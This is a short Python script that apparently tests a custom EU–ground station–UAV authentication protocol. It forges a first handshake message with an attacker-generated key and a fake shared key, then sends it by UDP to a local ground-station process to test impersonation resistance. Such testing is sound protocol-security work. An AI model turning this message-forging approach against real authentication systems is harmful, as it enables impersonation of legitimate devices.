# attack_impersonate_eu.py
import socket, json, time
from common import generate_ecc_keypair, serialize_pubkey, hash_data, derive_shared_key

GCS_ADDR = ('127.0.0.1', 8002)

print("[*] Starting impersonation attack... pretending to be EU001")

# Attacker generates own ECC key pair (not the real EU)
Pri_fake, Pub_fake = generate_ecc_keypair()
Pub_fake_str = serialize_pubkey(Pub_fake)

# Attacker chooses identities to impersonate
OID_EU = "EU001"
OID_GCS = "GCS001"
OID_UAV = "UAV001"
TS1 = str(time.time())

# Attacker fakes a "shared key" (random hex) — not derived via ECDH
fake_K = "deadbeefcafebabe" * 4  # 32 bytes fake hex
EU3_fake = hash_data(OID_EU, OID_GCS, OID_UAV, fake_K, TS1)

# Construct forged M1 message
M1_fake = {
    "OID_EU": OID_EU,
    "OID_GCS": OID_GCS,
    "OID_UAV": OID_UAV,
    "Pub_EU": Pub_fake_str,
    "TS1": TS1,
    "EU3": EU3_fake
}

print("[+] Forged M1 constructed and sent to GCS.")
sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
sock.sendto(json.dumps(M1_fake).encode(), GCS_ADDR)
sock.close()

print("[*] Attack complete — check GCS terminal for response.")
